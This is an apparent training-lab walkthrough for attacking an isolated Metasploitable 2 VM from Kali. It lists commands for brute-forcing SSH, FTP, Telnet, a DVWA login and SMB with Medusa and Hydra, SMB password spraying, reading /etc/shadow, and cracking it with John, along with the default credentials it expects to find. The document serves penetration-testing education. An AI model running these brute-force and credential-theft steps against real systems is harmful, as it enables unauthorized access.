# Medusa Lab — Execution walkthrough

Step-by-step run guide with the exact commands and the output you should expect
against Metasploitable 2. Run everything from the Kali VM after booting the lab.
Replace `<target>` with the Metasploitable IP from step 2.

> All credentials below are the well-known defaults of the intentionally
> vulnerable Metasploitable 2 image. This is a self-owned, isolated lab.

## 0. Prep (once)
```
cd medusa-brute-force
chmod +x scripts/*.sh
./scripts/gen_wordlists.sh
```
Expected: `wordlists/users.txt` and `wordlists/passwords.txt` created.

## 1. Confirm the lab is isolated
```
ip addr                      # Kali host-only IP, e.g. 192.168.56.101
ping -c2 <target>            # must succeed
ping -c2 8.8.8.8             # target itself must NOT reach the internet
```

## 2. Discover the target
```
sudo nmap -sn 192.168.56.0/24          # find the Metasploitable IP
./scripts/discover.sh <target> recon
```
Expected open services on Metasploitable 2 include:
`21/ftp (vsftpd 2.3.4)`, `22/ssh (OpenSSH 4.7p1)`, `23/telnet`, `80/http`,
`139,445/smb (Samba 3.x)`, `3306/mysql`, `5432/postgresql`, `8180/tomcat`.

## 3. Brute-force SSH with Medusa
```
./scripts/attack.sh ssh <target>
```
Expected: a hit for `msfadmin:msfadmin` (and likely `user:user`,
`postgres:postgres`). Medusa prints `ACCOUNT FOUND` lines; result saved to
`loot/medusa_ssh.log`.

## 4. Brute-force FTP / Telnet
```
./scripts/attack.sh ftp <target>
./scripts/attack.sh telnet <target>
```
Expected: `msfadmin:msfadmin` found on both.

## 5. Web login form (DVWA on Metasploitable)
Browse to `http://<target>/dvwa/login.php` first to confirm the form fields and
the failure string, then adjust `scripts/attack.sh` http-form parameters if
needed. Default DVWA creds: `admin:password`.
```
./scripts/attack.sh http-form <target>
```
Expected: Hydra reports a valid pair on the login form.

## 6. SMB chain — enumeration + password spraying
```
./scripts/smb_chain.sh <target>
```
Expected: enum4linux lists Samba shares and users; the spray confirms weak
accounts; validate with:
```
smbclient -L //<target> -U msfadmin
```

## 7. Offline hash cracking with John (bonus)
```
sudo cat /etc/shadow           # on the target after SSH login (lab only)
john --wordlist=wordlists/passwords.txt shadow.txt
john --show shadow.txt
```

## 8. Fill the report
Copy `report/report-template.md` findings into `report/report.md` with your real
IPs, commands and screenshots in `report/evidence/`.

## Troubleshooting
- Medusa "no route to host": wrong adapter — both VMs must be on the same
  host-only network.
- vsftpd 2.3.4 backdoor is unrelated to brute force; keep the scope to auth.
